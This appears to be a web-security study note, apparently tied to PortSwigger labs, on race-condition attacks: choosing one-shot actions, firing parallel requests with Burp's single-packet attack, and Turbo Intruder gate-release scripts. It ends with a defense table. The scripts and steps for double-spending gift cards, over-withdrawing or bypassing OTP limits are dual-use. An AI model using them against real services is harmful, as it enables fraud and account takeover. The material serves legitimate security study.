# 🏁 Race Conditions
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** Multiple requests hit the same logic in the tiny window before the app updates shared state — so a "once only" check passes multiple times.
>
> **FLOW:** FIND LIMITED ACTION → FIRE N PARALLEL REQUESTS (single-packet) → MEASURE OVER-LIMIT EFFECT
>
> **PRIMARY CHECKS:** redeem/withdraw/vote/apply-code actions that should be one-shot
>
> **GOAL:** Exceed a limit — redeem a gift card twice, over-withdraw, reuse a one-time code, multi-vote.

---

## 🎯 OBJECTIVE

A race (TOCTOU) exploits the gap between **check** and **use**. If the app reads state, decides, then writes — and you land many requests inside that gap — each sees the pre-update state and all succeed. The classic prizes: apply a discount/gift card N times, withdraw more than your balance, bypass anti-brute-force limits.

---

# 🔎 01 — TARGET SELECTION

> [!CHECK]
> Look for an action that is supposed to happen **once** or has a **limit**:
> - redeem coupon / gift card, "one per account" promo
> - withdraw / transfer against a balance
> - apply to a limited-stock purchase
> - 2FA / OTP attempts, email-change confirmations

---

# 💥 02 — EXPLOITATION

## The technique — send requests simultaneously
> [!WHEN]
> You must minimise the time gap between requests. Use Burp **Repeater → Send group in parallel** (single-packet attack for HTTP/2, or last-byte sync for HTTP/1).
```text
1. Capture the limited request (e.g. POST /redeem?code=GIFT50).
2. Add it to a tab group (20–50 copies).
3. "Send group in parallel" → single-packet attack.
4. Compare: did more than one succeed? (balance +N×, code used N times)
```

## Turbo Intruder (scripted, high concurrency)
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30,
                           engine=Engine.BURP2)
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')        # release all at once
```

## Sub-states & multi-endpoint races
```text
- Single-endpoint: N× the same request (double-spend)
- Multi-endpoint: step A + step B raced so B uses A's not-yet-committed state
- Partial construction: hit an object mid-creation (e.g. before privilege is finalized)
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> A limit meant to allow one succeeds multiple times: gift card applied twice, balance decremented once for two withdrawals, promo redeemed N times. Reproduce it — races are probabilistic; try several bursts.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Atomic DB operations / locking | Check-and-update in one transaction |
| Unique constraints | DB rejects the duplicate redemption |
| Idempotency keys | Same key → processed once |
| Serialize per-user sensitive actions | Mutex/queue the critical section |

---

# ⚡ 05 — QUICK REFERENCE

| Step | Action |
|---|---|
| Target | one-shot / limited action |
| Tool | Burp Repeater "Send in parallel" (single-packet) |
| Scale | Turbo Intruder, 20–50 concurrent |
| Confirm | over-limit effect; retry bursts |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **It's the gap between check and use.** Fire many copies of a "once-only" request *simultaneously* — the single-packet attack removes network jitter so they all arrive in the same window and each sees the stale state. Think beyond double-spend: multi-step and "partial object" races bypass limits too. Races are flaky — repeat the burst to confirm.

---

# 🧰 OPERATOR ARSENAL

### Burp single-packet attack
```text
1. Send the limited request to Repeater.
2. Duplicate the tab 20–50× (Ctrl+R repeatedly) → add all to a tab GROUP.
3. Group dropdown → "Send group in parallel (single-packet attack)".
4. Diff responses: >1 success = race won.
```
### Turbo Intruder (gate-release)
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30, engine=Engine.BURP2)
    for i in range(30):
        engine.queue(target.req, gate='1')
    engine.openGate('1')
def handleResponse(req, interesting):
    table.add(req)
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Identified a one-shot/limited action (coupon, withdraw, vote, OTP)
> - [ ] Fired 20–50 copies via single-packet attack
> - [ ] Checked for over-limit effect (double-spend / reuse)
> - [ ] Tried multi-endpoint + partial-construction races
> - [ ] Repeated bursts (races are probabilistic) to confirm

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
